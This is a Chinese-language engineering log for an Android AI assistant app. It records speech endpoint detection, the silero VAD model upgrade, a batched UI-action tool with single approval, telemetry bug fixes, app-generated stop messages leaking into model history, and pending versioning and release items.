| `FLOOR_RMS` | 0.006（≈ -44 dBFS） | 真人即便很轻也在 0.02 以上，底噪基本在 0.005 以下 |

门限不是写死的一个数：取全段帧 RMS 的 **10 分位**当底噪估计，乘 3，再夹在
`FLOOR_RMS` 和 `MAX_GATE`（0.08）之间。原因是手机底噪横跨三个数量级——安静卧室
0.0005，地铁 0.02。写死的门限要么在安静环境放过底噪，要么在嘈杂环境吃掉轻声说话。
10 分位而不是中位数：说话帧通常占多数，低分位更接近真实底噪。
封顶是为了「整段都在说话、没有静音可采样」时不被自己的低分位误杀（有单测钉这条）。

**一个自己踩出来的 API 陷阱**

第一版写成两个都是 `(FloatArray, Int)` 的重载：`voicedMillis(pcm, sampleRate)` 和
`voicedMillis(frames, frameMs)`。编译器直接报 conflicting overloads；更糟的是单测里
`hasSpeech(pcm, rate)` 把 16000 当成帧长，每个样本被当成一帧——一段 30ms 的敲桌子
噪声被判成「说了 8 秒话」。现在 PCM 入口叫 `hasSpeech`，帧入口叫 `hasSpeechInFrames`，
名字分开是唯一可靠的防呆。

**流式也要拦**

`StreamingAsr` 的端点规则第一条 `mustContainNonSilence = false`（为了「说完自动停」），
副作用是纯静音也可能被判停，于是上层收到一句凭空的文本。流式不缓存 PCM，所以
`Session` 边收边把每块压成 20ms 粒度的 RMS（块内均匀），收尾时走同一个判据。

**判据** `scripts/qa/run-asr-silence-verification.sh`（12 条）：判定在放大之前（比行号）、
阈值只有一份、流式入口没串用、单测覆盖五个现场（全零 / 底噪 / 瞬态 / 轻声 / 连续说话），
外加两个反向自检——删掉判定必须红、把判定挪到 `normalize` 之后必须红。

实测变异：摘掉 `StreamingAsr` 的判定 → [C] 红、退出码 1；把判定挪到放大后 → [E] 红。

**还欠什么**

- 「嗯」「啊」这类单字应答，200ms 门槛能过，但 `SpeechLogic.FILLERS` 会把它丢弃——
  这是**聊天页**的行为（`PetVoice` 走 cleanResult）。若用户确实只想说「嗯」，会被当成
  没听清。这条没改，先记着。
- 这套判据只在 JVM 上验过（合成波形）。真机底噪分布是否落在假设范围内，要等下一次
  真机日志里的「判为无人声：有声 Xms / 全段 Yms」来校准。

---

### 5.15 ui_batch：把 N 次往返压成一次（治「慢」）

**由来**：用户真机反馈「无障碍操控又慢」。拆开看，慢的不是点击（几十毫秒），是
**每一个界面动作都要一次完整的模型往返**：

```
往返1 → ui_tap(搜索框)   网络 2~5s + 回执 1.5s
往返2 → ui_input("天气")  网络 2~5s + 回执 1.5s
往返3 → ui_key(enter)     网络 2~5s + 回执 1.5s
往返4 → ui_tree           网络 2~5s + 回执 1.5s
往返5 → ui_tap(第一条)    网络 2~5s + 回执 1.5s
```

五个动作，五份网络时间。**本地那部分省不掉（回执要等界面稳定），网络那部分能省四份。**

**做法**：`automation/UiBatchTool.kt`，一次提交最多 8 个动作，顺序执行，返回每步结果。
没有走 dsh 的 PTC 路线（模型写代码调工具）——那要引入 JS 解释器，而北辰的瓶颈是
往返次数，不是表达力。动作数组能吃掉 80% 的收益，代价是零新增依赖。

**三条边界，缺一条就出事**：

| 边界 | 为什么 |
|---|---|
| 白名单写死 7 个动作，**不含 ui_screenshot** | 一批 8 个截图 = 8 张图回灌，直接打爆上下文 |
| 不做 `ui_` 前缀匹配 | 前缀匹配等于把「一次审批」变成「任意 ui 工具批量执行」，以后新增的危险工具会被自动纳入 |
| 先整体校验、再开始执行 | 半途因一个拼错的 action 停下，前面点掉的动作收不回来。判据用**行号比**，不看有没有写校验 |

**整批只审批一次**——这是体验改进的核心，用户从点 5 次「允许」变成点 1 次。
代价是审批卡看不到每步细节，所以 description 里写明「批内必须是同一个意图的连续操作」。

**顺手修的一处语义冲突**：系统提示原文是「每次操作后界面已变，必须重新 ui_tree」。
有批处理之后这句会让模型在批内犹豫（到底该不该中途读树）。改成「用 ui_batch 时整批
执行完再 ui_tree，批内不要重读」，同时在前一句加了批处理的引导。长度 668 → 785 字符，
上限 4000，余量充足。

**判据** `scripts/qa/run-ui-batch-verification.sh`（16 条）：存在与注册顺序、白名单边界、
先校验后执行、审批与只读标注、失败带 hint、审批卡必须说人话，以及两个反向自检——
白名单注入 `ui_screenshot` 必须红、摘掉 `needsApproval` 必须红。两次变异实测均捕获。

**还欠什么**

- 8 这个上限是拍的：再多，模型给的后半段坐标几乎必然已经过时。真机跑几轮后按失败率调。
- 批内每步仍走 `runOnService` 的完整回执（最多 1.5s/步），8 步就是 12s。理论上中间步
  可以用短回执、只在末步等完整回执，但那样要改 `runOnService` 的契约，等实测数据再说。
- 只有真机能验：模拟器点不动，且没有模型来生成批次。

---

### 5.16 「说完自己停」这句话，一直是假的

2026-11-21 核对语音链路时发现的。不是文案问题，是缺失。

**缺陷本身**：聊天页语音面板上写着「正在听（说完自己停）」。但引擎选择是
`AsrRouter.active()` → 「准的优先」，装过 paraformer 就用它（`accurate.isInstalled()`）。
paraformer 是整段模型，会话里 `isEndpoint()` **恒返回 false**——它只在松手时认一次。
于是用户说完话：

- 录音不停，要手动点「说完了」，或者一直录到 `MAX_MS = 30_000`；
- 界面上一个字都不出（整段模型收尾前不产出文本），一直停在「说点什么…」。

用户看到的就是「按了麦克风，然后卡住」。这个缺陷活了很久，因为**没有任何一层会报错**：
没异常、没告警、日志里只有一行「离线识别完成」，而且它确实能认对——只是要先手点一下。

**做法**：`SpeechPresence.Tracker`，增量版的人声判据。每收一块音频（录音循环固定
100ms）算一个 RMS，喂进去；尾部连续静音超过当前阈值就报端点。
`OfflineAsrEngine.Batch.isEndpoint()` 改成读它。阈值怎么定见下一节 5.17。

**为什么不直接换 silero_vad.onnx**：那要引 onnxruntime-android + 1.9MB 模型资产，
而 `VoiceArbiter`/sherpa 那条离线链路本来就在。能量判据的短板是「响就是人声」，
补一条对比度就够了；换模型是另一个量级的改动（依赖、体积、真机不可验）。

**三条判据，缺一条就出事**：

| 判据 | 不做会怎样 |
|---|---|
| `voiced >= MIN_SPEECH_MS`（200ms） | 用户按下麦克风稍一犹豫（1 秒没开口），会话被判「说完了」并提交一句空话 |
| 有声就清零尾部静音 | 一段有停顿的话会被从停顿处切开（"我想想……就这样吧"只剩前半句） |
| 对比度：有声段均电平 ≥ 底噪 × 3 | 空调声自己把会话关掉——见下 |

**对比度这条是写测试时才发现的**。逻辑推演：录音开头窗口不足 10 个样本，
`gateOf` 只能退到绝对下限 `FLOOR_RMS = 0.006`；空调 0.01 高于它，于是这 1 秒被误计成
「有声」。之后门限正常了，空调被判静音，`silence` 一路累积到 1000ms——**用户什么都没说，
界面自己关了**。变异实测（去掉 `hasContrast()`）复现了这个数字：`voiced=900, silence=1100`。

判据因此加了一条事后核验：有声段的平均电平必须比当前底噪高 3 倍。空调的「有声」和
「底噪」都是 0.01，比值 1，不通过；真人说话 0.05 对底噪 0.001，比值 50，通过。
这条正好是 `gateOf` 的定义式，只是从「事前定门限」换成「事后核验」。

**一个必须挡住的连带伤害**：`LocalSpeechInput` 同时被聊天页面板和桌宠用。
桌宠是**按住说话**，用户按住期间停下来想词是常态。所以 `start(autoStop: Boolean = true)`，
桌宠显式传 `false`。默认值给 `true` 是因为聊天页面板上那句文案本来就是「说完自己停」——
默认值应当与文案一致。

**判据** `scripts/qa/run-speech-endpoint-verification.sh`（18 条）：
A1–A14 行为（没开口不停、干脆的人 800ms 收、句中停顿不切且抬高阈值、半声哼不算、
空调不误关、空调里说话照停、非法块丢弃、自适应区间自洽、阈值恒大于最长停顿、
开麦愣神不抬高阈值、阈值可钉死、与整段判据同结论），B1–B4 源码接线（端点不再是
`= false`、每块都喂 Tracker、桌宠真的关了、面板真的没关）。变异四条：
M1 阈值改成「等于停顿本身」→ A3/A8/A12 红；M2 去掉「愣神不算停顿」→ A13 红；
M3 停顿统计去掉 800 上限 → A7 红；M4 自适应上限放宽到 3 秒 → A10 红。全部 CAUGHT。

---

### 5.17 静音阈值跟着说话人走

5.16 把「尾部静音满多少算说完」定成 `END_SILENCE_MS = 1000`。这个数字是拍的，
两头都不对：短了切句子，长了每人每句都多等一秒。而「多长算停顿」本就因人而异——
有人一口气说完，有人每三个字停一下，一个常数不可能同时对这两种人正确。

**改法**：`Tracker` 记录本次录音里最长的一次**句内停顿**（有声块到来时，
把刚清零的 `silenceMs` 记进 `maxPauseMs`），阈值取 `maxPauseMs + 500`，
夹在 `[MIN_END_SILENCE_MS = 800, MAX_END_SILENCE_MS = 1300]`。
一句话里没停过 → 800ms 就收；停过 600ms → 1100ms 才收；停过 700ms → 1200ms。
对外暴露 `endSilenceMs` 只读属性，让调用方和日志能看见「此刻按什么在判」。

**三条刻意的约束**：

1. **只统计 1..800ms 的停顿**。超过 800 的停顿本来就要判停，记进统计只会让
   后面的句子更慢——A7（空调响 2 秒后说话）实测会被拖到 1300 才收。
2. **`voiced > 0` 之前的静音不算句内停顿**。开麦先愣 700ms 不该把整句拖慢。
   这条测试最初写成「愣神 2 秒」，但 2 秒超过统计上限，任何实现都能过——等于没测；
   改成 700ms 才抓得住（变异 M2）。
3. **阈值只升不降**。同一句里已经证明这个用户会停这么久，降回去只会让后半段
   更容易被切。代价是同一句里越往后越慢，这是「宁慢不切」的延续。

**为什么不改成 silero VAD 彻底解决**：能量判据的短板是「响就是人声」，需要频谱才能
分辨「稳态噪声」和「持续说话」。但换模型要引 onnxruntime + 1.9MB 资产，且真机不可验。
自适应解决的是「阈值不该是常数」，不是「能量判据不够」——后者另开一条。

**真机怎么验**：P32 四条。核心是 P32-2：停 0.6 秒不该被切，且后面同样长的停顿
也不该被切（证明阈值确实跟着走了）。P32-3 是反向检查：开麦愣 1 秒不该把整句拖慢。

---

### 5.18 MAX_GATE 这个缺陷，决定不改

5.16 的「还欠什么」里记着：地铁这类底噪 0.02、说话 0.06 的环境，`MAX_GATE = 0.08`
会把说话判成静音 → 永不判停。核对后发现原描述有两处不准，不能照着改：

1. **算错了**。底噪 0.02 时 `0.02 × 3 = 0.06 < 0.08`，封顶没生效，门限是 0.06，
   说话 0.06 刚好通过。真正触发封顶要底噪 ≥ 0.0267，此时门限被压到 0.08，
   说话在 0.06–0.08 之间才全判静音。
2. **不是「永不判停」的前置条件**。即便全判静音，`voiced = 0 < MIN_SPEECH_MS`，
   `shouldEnd()` 也是 false，后果就是「不自动停，用户手点」——和 5.16 修之前的
   表现一样，不是新引入的回归。

试过三种改法，全部在别的场景塌掉：

| 改法 | 塌在哪 |
|---|---|
| 去掉封顶 | 底噪 0.03 时门限 0.09 > 说话 0.06，更糟 |
| 封顶改成「窗口 p90 的 85%」 | 只有底噪 0.002 时会降到 0.0017 < 底噪，稳态噪声全判有声 |
| 封顶改成「p90 × 1.1」 | 地铁底噪 0.03、说话 0.06 时 0.066 > 0.06，说话判静音 |

根因是时间域里「高电平稳态噪声」和「持续说话」不可分（要靠频谱）。而改 `gateOf`
会连带改整段判据 `hasSpeech`——那是「没人说话时不许识别出字」的唯一闸门，
改激进就会把 5.16 之前那个「空按麦克风吐出 3 个字」的老 bug 放回来。

**结论：常数不动**。代价是嘈杂环境里自动停可能不生效，用户手点一下。要真解决，
走 5.16 提到的 silero VAD，而不是继续调这几个常数。

### 5.19 接了 silero VAD（2026-11-22），5.18 的缺陷从根上绕开

5.18 的结论是「时间域解不了，要频谱」，这轮把频谱那半接了。**5.18 那一套常数一个没改**
——`Tracker` 整条保留，当降级路径用。

**关键发现：不用重编 so、不用加依赖。** 仓库里 `libsherpa-onnx-jni.so` 一直带着
VAD 的 JNI 符号（`Java_com_k2fsa_sherpa_onnx_Vad_*` 共 12 个），只是从没写过 Kotlin 那半边。
从 so 的字符串里读出实际版本是 **v1.13.8**，按该 tag 的官方 `Vad.kt` 抄绑定，
字段名一个不改（JNI 用 `GetFieldID` 按名字取，改一个就静默返回 0）。
APK 只多了 629KB 的 `silero_vad.onnx`（`androidResources.noCompress` 已含 `onnx`，
否则 `AssetManager` 读不到）。

**分层**（与项目一贯做法一致：判据进 core，壳只接线）：

| 层 | 文件 | 职责 |
|---|---|---|
| 纯逻辑 | `core/voice/SpeechPresence.VadEndpoint` | 输入「这块是不是人声」，输出「说完没有」 |
| 绑定 | `app/k2fsa/sherpa/onnx/Vad.kt` | 照官方 v1.13.8，12 个 external 签名 |
| 壳 | `app/audio/asr/SileroVad.kt` | 加载模型、喂样本、异常翻译成 `null` |
| 接线 | `app/audio/asr/OfflineAsrEngine.Batch` | 双路径 + 失败降级 |

**四个刻意的取舍**：

1. **两条判据同时喂**，不是「有 VAD 就不算 RMS」。VAD 在某一句中间崩了（ONNX 偶发），
   Tracker 已经攒着这半句，切过去就能接着判；否则用户遇到的是「这一句永远不自动停」。
   多算一次 100ms 块的 RMS 是 1600 次乘加，可忽略。
2. **VAD 不需要自适应阈值**。Tracker 那套自适应是为了「按停顿习惯放宽」，VAD 已用
   `minSilenceDuration = 250ms` 消化了短停顿，只需固定 `VAD_END_SILENCE_MS = 500`，
   端到端约 750ms，比 RMS 的 800ms 略快。
3. **整段「有没有人说话」也换了判据**（`voiced > 0`，不是 `>= 200ms`）。模型要求连续
   200ms 语音才翻 true，门槛已经由模型承担；拿 100ms 粒度的块累计去比 200ms 会误杀短句。
4. **`maxSpeechDuration = 30s`**（官方默认 5s）。5s 会在长句中途强制切段、把
   `isSpeechDetected()` 打断，表现为「说到第 5 秒被判说完」。上限本来就在录音层。

**判据** `scripts/qa/run-vad-endpoint-verification.sh`（18 条）：A1–A10 时间规则
（含 200/500 边界正反两侧），B1–B8 接线（模型在 assets / 未压缩 / 12 个签名齐 /
模型名与文件名一致 / 失败返回 null / 双路径 / 整段判据 / 释放）。变异 4 条全部 CAUGHT：
阈值 500→100 → A2/A8/A10；去掉最小语音门槛 → A1/A4；有声不清零 → A3；reset 不清 → A7。

**还欠**：真机验证（P33）。频谱那一半在 JVM 上给不了——「地铁里能不能分清人声与噪声」
只有真机能判。若真机发现嘈杂环境误触发（把噪声当人声），把 `threshold` 从 0.5 调到 0.6；
若发现轻声说话被漏，往下调到 0.4。别同时动 `minSpeechDuration`，那是短句的生死线。

### 5.20 模型从 v4 换成 v5（2026-11-22），以及一个差点踩空的窗口尺寸

5.19 打进包的是 **v4**（k2-fsa 导出的 `silero_vad.onnx`，643,854 字节）。
当时选它的理由是「官方表里 629KB 那一行」，没深究版本。这轮换成 **v5**（官方 2,327,524 字节）。

**换的依据是实测，不是别人的 benchmark。** 用 `sherpa-onnx==1.13.8` 的 Python 轮子
（与 APK 里 `libsherpa-onnx-jni.so` 同版本的 C++ 代码路径）直接推理，60 秒真人语音
逐帧统计「判为人声」的比例：

| 模型 | 纯语音 | 叠加 σ=0.05 白噪声 | 960ms 纯白噪声误报 |
|---|---|---|---|
| v4（643,854 B） | 76.6% | **44.9%** | 20/60 帧（33%） |
| v5（2,327,524 B） | 83.1% | **79.9%** | 0/60 帧 |

噪声下 v4 掉 31.7 个点、v5 掉 3.2 个点。更关键的是**两个方向同时错**：
v4 既把噪声当人声（33% 误报），也把人声当噪声（命中掉到 44.9%）。
前者表现为「该停不停」，后者表现为「说一半被截断」——真机上都会被归因成「语音不好用」。

**TEN VAD 没换。** 官方 benchmark 说它赢 silero，但第三方实测（三首歌曲）TEN VAD 把
94% 判为人声、v4 是 64%、v5 只有 3%。它的优势是延迟与体积（RTF 0.0086 vs 0.0127，
lib 小 86%），而我们的瓶颈不在推理延迟（500ms 是 `VadEndpoint` 自己加的）。

**差点踩空的坑：v5 的窗口是 576，不是 512。** v4 是 512（32ms @ 16k），v5 是 576（36ms）。
`SileroVadModelConfig.windowSize = 512` 传进去**不会报错**：`VadModel::WindowSize()`
由模型形态决定，返回 576，`acceptWaveform` 按 576 攒帧。但只要有谁把这个常量当成
「一帧喂多少样本」去手工切帧，就会撞上 `IsSpeech: n: 512 != window_size: 576` ——
C++ 侧是 `exit(-1)`，不是异常，Android 上表现为**整个进程当场消失**。
所以这条写进了 `SileroVad` 的类注释，B1 也用体积而不是文件名当身份判据。

**顺手补了可观测性。** VAD 加载失败是静默降级到 RMS 的（5.19 的设计，不能因为一个模型
坏了就让麦克风不可用）。但静默降级会把「模型没加载」伪装成「模型效果一般」，
真机验证时这两种情况的处置完全相反。所以：

- `AsrSession` 新增 `endpointLabel`（默认「原生端点」，流式模型不用改）
- `OfflineAsrEngine.Batch` 用 getter 实时返回「silero v5」或「RMS 回落」——写成常量的话
  VAD 中途崩了界面不会变
- 聊天页语音面板显示「端点判定：silero v5」

判据加一条 **B9**（标签真的从引擎传到界面），共 19 条。

包体：1.841 → 49,112,639 字节；v4→v5 净增 1,683,670 字节。

### 5.21 批执行的真机九关跑完了（2026-11-23），两个遥测缺陷当场修掉

在**用户自己的手机**上（不是模拟器——云端 TCG 模式要 7372MB 磁盘而只剩 4555MB，
KVM 又被宿主关掉，两条路都堵死了）把批执行的判据跑完了。结论先摆出来，因为它决定
后面两个 bug 算不算「值得修」：

| 关 | 结果 | 依据 |
|---|---|---|
| 0 冒烟 | ✅ | 每次调用 start/end 1:1，`turn.end` 全是 completed |
| 1 只读并行 | ✅ | 三轮数据区间全交叠（1058–1162 / 1115–1129 / 1617–1651）|
| 1 保序 | 🟡 间接 | call id 唯一 + `awaitAll` 按序返回；直接证据要抓请求体，只能 mock |
| 2 含写串行 | ✅ | 三个 `write_file` 零重叠、严格递增 |
| 3 两个 `__use_tools` 同批 | ❌ 测不出 | 模型自己合并成 `groups:"ui,memory"` 一个调用 |
| 4 未启用工具 | ❌ 测不出 | 模型先 `__use_tools` 把组开回来，`tool_not_enabled` 走不到 |
| 5a 流式中途停止 | ✅ | `llm.end ok=false dur=3850`，1ms 后 `turn.end cancelled` |
| 5b 工具执行中停止 | ✅ | 无悬挂、无孤儿 start；但 `dur` 记成 0（见 bug 一）|
| 分块限流 | ✅ | 6 个 `read_file` 呈 5+1：第 6 个 start 落在第 5 个 end 之后 |

**bug 一：取消路径把 `dur` 写成 0。** 两次 `shell_run sleep 30` 实际跑了 2194ms /
9739ms，`tool.end` 里一律 `dur=0`。根因是 `closePendingToolResults` 硬编码 `0L`——
它手里只有 callId，而 `tool.start` 的墙钟只有 `TurnClock` 知道。现在 `TurnClock` 增
`startedAt: ConcurrentHashMap<callId, Long>`（并发写是因为同批工具并行执行）与
`elapsedSinceToolStart(callId)`，取消路径改用它。表跟着回合对象回收，不跨回合增长；
**没有派发记录的调用仍返回 0**——批次里还没轮到就被取消，它确实一秒没跑，0 是事实。

后果值得写清楚：这条数值是遥测里唯一能回答「用户等了多久才按停止」的东西。丢了它，
就永远无法判断「该不该给一个更快的取消入口」。

**bug 二：日志短 id 截 6 位，同批并行调用全打印成 `call_0`。** 真实 id 形如
`call_00_ny3UxcMRXPYSqmrW54W09467`，**前 6 位恰好是 `call_0`**。流水里的全 id 证明
三个调用完全唯一（`call_00_` / `call_01_` / `call_02_`），日志里却三家相同——2026-11-23
的验证一度把它当成「call id 真重复」，差点去改 UI 的归并键（把 `call.id` 换成
`(step, index)`）。那会是一次为了修一个不存在的缺陷而引入的真改动。

判定搬到零依赖的 `CallIdShort.kt`（`shortCallId`，10 位）。**为什么不在原地改常量**：
`LoggingTurnObserver` import 了 `AgentLogger`（协程 + 文件 IO），进不了变异门禁的
kotlinc + JUnit 闭包——这条判定从加进去那天起就没有判别力。抽出来之后 T8 能打靶，
M53 把 10 位改回 6 位立刻红。

判据：T7（取消时长）、T8（短 id 区分度），变异 M52 / M53。trace 组 8 条断言全绿，
7 条变异全捕获。

**第 3、4 关为什么不再试了。** 不是防御失灵，是真实模型天然走不到：
`__use_tools` 是留给模型的**正路**（裁剪的本意是省 token，不是限权），它一走正路就
永远撞不到 `tool_not_enabled`。反复试第四次只会得到同一个结果。要验这两条只能上
mock 的 `use2` / `uitap` 触发词——强制下发一个当前不可用的工具。

**记着但不修**：导出流水偶发重复事件与断行（某次 343 行里 6 组重复、2 行残片，
其中一行从中间开始）。只影响遥测统计，不影响任何功能判断；根因要拿手机上的源文件
`files/logs/turns-*.ndjson` 原件才能分清是写入竞态还是导出复制那一步。

### 5.22 真机复验两处修复，顺手抓到一个会「教坏模型」的缺陷（2026-11-23）

装了 1.863（`debe7f1` 那个包）在用户手机上复验，两处修复都拿到了硬证据：

| 项 | 修前 | 修后（真机） |
|---|---|---|
| 同批并行的短 id | 三个都打印 `call_0` | `call_00_97` / `call_01_NO` / `call_02_oo` |
| 取消时的 `dur` | `0` | `7499ms` / `8801ms`（实际数了 5 秒 + 审批） |

并行本身也复验了一次：三条 `read_file` 的 start 落在 1411/1423/1424，end 落在
1509/1526/1544，两两交叠；串行下限 309ms，实测总跨度 133ms。

**然后是这次最值得记的一条：界面文案会教坏模型。**

现象：用户发「执行 shell 命令 sleep 20」，不到 1 秒界面上出现「⏹ 已停止。本次没有生成
任何内容。」，用户以为「一发出去就自己停了」。流水里却是 `turn.end status=completed`，
`llm.end ok=true calls=0`，日志里**没有**「用户请求停止运行」。三条证据拼起来指向一件事：
**这句话是模型自己输出的**。

判据很硬：那条气泡带着 `↑7.0k ↓13 tokens`，而 `stopItem` 构造时根本不传 usage——
只有模型真吐了内容、走了 `append(msg, turnUsage)` 才有这一行。13 个 token 正好是那句
话的长度。

根因是历史污染：用户之前两次误点停止，App 把「⏹ 已停止。本次没有生成任何内容。」
既上屏也 `appendToStore` 落盘，于是它成了 `TurnRecord.variants` 里的一条 assistant
**真实回答**。模型看到的历史是：

> 用户：发送 sleep 2 → 助手：⏹ 已停止。本次没有生成任何内容。
> 用户：发送 sleep 20 → 助手：⏹ 已停止。本次没有生成任何内容。

于是它学会了这个模式：遇到 shell 命令就回「已停止」，一个工具都不调。新建会话（历史干净）
之后两轮立刻正常：`__use_tools{shell}` → `shell_run{sleep 20}` → 取消 → `dur=7499/8801`。

修法：`UiItem.Assistant` / `MsgRecord` 增 `synthetic: Boolean = false`（旧文件缺字段按
false 读，与改动前一致），四处界面文案打标——停止提示、空回答兜底、失败说明、
regenerate 的「（模型未返回内容）」占位；`PriorTurnMapping.toPriorTurn()` 见到
`synthetic` 就把 `answer` 置空。置空而不是丢整轮：`buildPriorMessages` 对空 answer
只发 user 一条，**用户问过什么**的上下文保住，伪造的助手发言不进去。

**为什么这个缺陷特别值得记**：它不是崩溃、不是报错、日志里全是 `completed`。
它看起来像「模型变懒了」，实际是 App 把自己的提示音喂回去当训练样本。
凡是「界面造文案 + 落盘 + 回灌历史」这条链上的，都要问一句：这句是用户该看见的，
还是模型该看见的？

顺带修掉另一件用户直接指出的事：**消息时间按 UTC 显示**。北京时间 21:45 的消息显示成
`13:45`，用户原话「这时间是哪里的，看不懂」。`ChatTime.partsOf` 按 UTC 拆时分，
注释还写着「最多差一天，可接受」——跨日边界那一晚差得不是一天，是日期。

`format` / `precise` 增 `offsetMs` 参数（默认 `TimeZone.getDefault().getOffset(ms)`，
跟随设备时区；有夏令时的地区按当日实际偏移），拆解改用 `floorDiv` / `floorMod`
（负偏移时 UTC 23:30 不会被算成次日）。测试全部显式传 `0` 保住原有断言口径，
另加 CT1–CT6（北京时间进位、负偏移、跨日周几、UTC 口径不变、0 时间戳、localOffset）。

判据 / 变异：`ChatTimeTest` 6 条进新组 `chattime`，M54（拆解丢 offset）/ M55（周几按
UTC 天数）全 CAUGHT；`BranchVerification` 新增 SYN1–SYN4（合成答案置空、对照不误伤、
JSON 往返、渲染还原），`HistoryCompactorVerification` 新增 B4/B5 源码约束。

---

## 6. 未决事项

| 事项 | 状态 | 怎么办 |
|---|---|---|
| 版本号改三段式（`1.2.1` 那种） | **方案已定，等用户发话** | 现在 `versionName = "1.$versionCode"`（versionCode 就是 CI run 号），照着涨下去会到 `1.1000`，看着不像版本号。用户 2026-11-26 拍板：**等他喊「所有问题修完 + UI 重做完」之后再改**，届时要 `1.2.1` 这种形式，不要 `2.0.0`（他觉得 2.x 应当是真正的大版本更替）。做法：新增 `version.properties`（`semver=1.2` / `semverBaseRun=<当期 run>`），`versionName = "$semver.$patch"`，`patch = versionCode - semverBaseRun`。**`versionCode` 必须继续等于 `GITHUB_RUN_NUMBER`**——`UpdateChecker` 是从 Release 标题 `(run N)` 里抠数字再和本机 `versionCode` 比大小的，改了自动更新就断；而且 Android 要求它单调递增。显示上保留构建号可追溯：`1.2.1（build 912）`（诊断包本来就是 `versionName (versionCode)` 格式，自动带上） |
| 正式发版（贴 tag 长期挂着的那个） | **v1.895 已发（2026-11-26），之后照这个走** | 现状：`latest` 是滚动标签，每次构建覆盖一次，适合自己装机，**不能被长期引用**（今天发给别人的链接，明天点开就是另一个包）。上一批正式版是 v0.27–v0.34，2026-11-11 之后 15 天、几百次构建全在 latest 上打转，那批还挂着旧名字「AgentKit」。入口：`workflow_dispatch` 的 `formal_tag`，填 `v1.895` 即额外建一个长期 Release，`--latest=false` 不抢徽章，发完自查徽章并自愈，修不回来则红。**v1.895 实测通过**：Full release（不带 Pre-release 标签）、资产 `app-release.apk` 48.49 MB、徽章仍在 latest。命名跟着 `versionName` 走（`v1.895` ↔ App 里 `1.895 (895)`）；等版本号切成三段式以后再改用 `v1.2.1`。见 §5.4 |
| CI 最后一次构建结果 | **1.995 全绿**：run 48707731037（2026-12-11 11:42，build 与 mutation-gate 均 success，后者本地复跑 **185 条变异全 CAUGHT**），包 51,004,962 字节，versionCode 995 / versionName 1.995；Release `latest` 标题「北辰 latest (run 995)」。**本行此前停在 1.848，落后 103 个版本**——11-22 之后有 134 个提交（记忆会失效 / 更新多线路择速 / 审批档位 / 过程轨迹 / 日志查磁盘 7 天），本地沙箱直到 12-01 才拉平。**另：远端一条真机报告都没有**，不是没验——11-23～25 那批报告存在用户本机、未推远端、后被清理（见 `docs/ops/真机证据索引-2026-11.md` 顶部）。 |
| 「说完自己停」+ 自适应阈值（P31/P32） | **已出包，待真机** | 行为判据 18 条 + 变异 4 条全 CAUGHT，`core` 单测 22 条通过。但「0.8 秒收会不会显得急」「1.3 秒上限够不够」只有真机能判，见 §5.16 / §5.17 与手册 §4.10–4.11 |
| silero VAD 端点（P33，2026-11-22） | **已出包 1.842（模型 v5），待真机** | 5.18 的「地铁里分不清人声与噪声」从根上绕开：频谱判据替换音量判据，RMS 保留为降级路径。模型从 v4 换到 v5 后，噪声下的帧命中率 44.9% → 79.9%（见 §5.20）。判据 19 条 + 变异 M1–M3 全 CAUGHT，CI 全绿。语音面板新增一行「端点判定：silero v5 / RMS 回落」，静默降级从此可见。**频谱那一半 JVM 给不了**——「电视开着还能不能停」「嘈杂环境不说话会不会乱出字」只有真机能判。见 §5.19、§5.20 与手册 §4.12 |
| 取证三修（P34，2026-11-22） | **已出包 1.844，待真机** | 云机实测发现：诊断包 345 行里 279 行是 `[CapabilityChain]`且相隔 10 秒逐字重复（崩溃现场被顶出 300 行窗口）；本地包 `versionName` 算出「1.14」冒充正式版；无障碍只有两态、说不清「开关开着却没连上」。修法：指纹去重（`core/capability/ResolutionFingerprint.kt`，纯函数、harness 直测）、版本号加 `-local`、`A11yState` 三态。**另查清：`adb install -r` 会清空无障碍授权**，每次升级都要重开。判据 20 条 + 变异 M1–M6 全 CAUGHT；变异与判据均已进 CI（run-all 自动收集）。**一次自我更正**：最初把「未连接」归因于 uiautomator 抢占，复现证伪。见 `polaris-真机验证/云机验证-1.842.md` |
| 无障碍第三态真正修出来（2026-11-22 第二轮，1.845） | **云机三态已验完，手机只剩一眼** | 1.844 虽然加了第三态，但探针用的是 `getEnabledAccessibilityServiceList()`——它会把 AMS 记进 `Crashed services` 的服务过滤掉，所以「开关亮着、服务没绑上」在探针眼里和「没开」一样，第三态成了死分支。改读 `Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES` 原文（+总开关），解析下沉到 `core/capability/A11yStatus.kt: isA11yServiceListed` 由 JVM 直测（D 组 10 条，判据共 30 条）。**复现路径**：`am force-stop` 杀已绑定进程 → AMS 记 crash 且拒绝重绑 → 设置项写回也不绑；关一次再开才恢复——这就是真机上「开关是开的但用不了」。三态截图在 `polaris-真机验证/云机截图/`。**两条自我更正**：①上一轮说「第三态没复现」实为探针读不到；②`uiautomator dump` 会重建服务实例（AMS 侧仍 bound），中间 1–2 秒 UI 会闪「被占用」，用它验收 UI 状态不可信，改用 `screencap`。判据 30 条、架构守卫 23 条、变异 M7/M8/M10/M11/M12 全 CAUGHT；M9 证出 `"null"` 字面量特判是死分支已删 |
| 余额查询显示「查询失败：null」（2026-11-22 真机截图） | **已修，1.848 已出包** | 两个缺陷叠加。①`BalanceService.query` 是全项目**唯一**没包 `withContext(Dispatchers.IO)` 的网络客户端（ClaudeClient / GeminiClient / LocalLlamaClient / MCP / 市场 / 媒体生成都有），却被 Main 上的 `rememberCoroutineScope().launch` 调用 → Android 抛 `NetworkOnMainThreadException`（**无参构造，message 为 null**）→ `runCatching` 吞成 failure → UI 拼 `"查询失败：${it.message}"` → 屏幕上就是「查询失败：null」。②Base URL 默认带 `/v1`，而余额接口在根路径 → 404。修法：函数体整体进 `Dispatchers.IO`；显式 `catch (CancellationException) throw`（取消不再被写成失败）；文案统一走 `core/llm/BalanceFailure.describe`——按异常种类给中文、兜底必带异常类名、**永不出现 null 字面量**。判据：W-29 新增 13 条（37 通过）+ 新 `run-balance-e2e-verification.sh` 6 条（本地起假供应商、真发 HTTP：`/v1` 404 → 换根路径 → 读到 `110.00`；401 只打 2 次不重试；取消不被吞）。变异 M1（切回 Main）/M2（UI 重新拼 message）/M3（兜底透传 message）/M4（去掉 `/v1` 兜底）全 CAUGHT，其中 M3 直接复现出「查询失败：null」。**顺带查清**：对话里模型说「我帮你查余额」是能力幻觉——`BalanceService` 只被设置页按钮调用，没有对应工具。**同款 `e.message` 拼接在 UI 还有 8 处**（BuildScreen / McpScreen / ModelSettings / PermissionFacade / MediaScreen / ContainerScreen），未批量改：它们都在 IO 线程里跑，风险远低于这一处 |
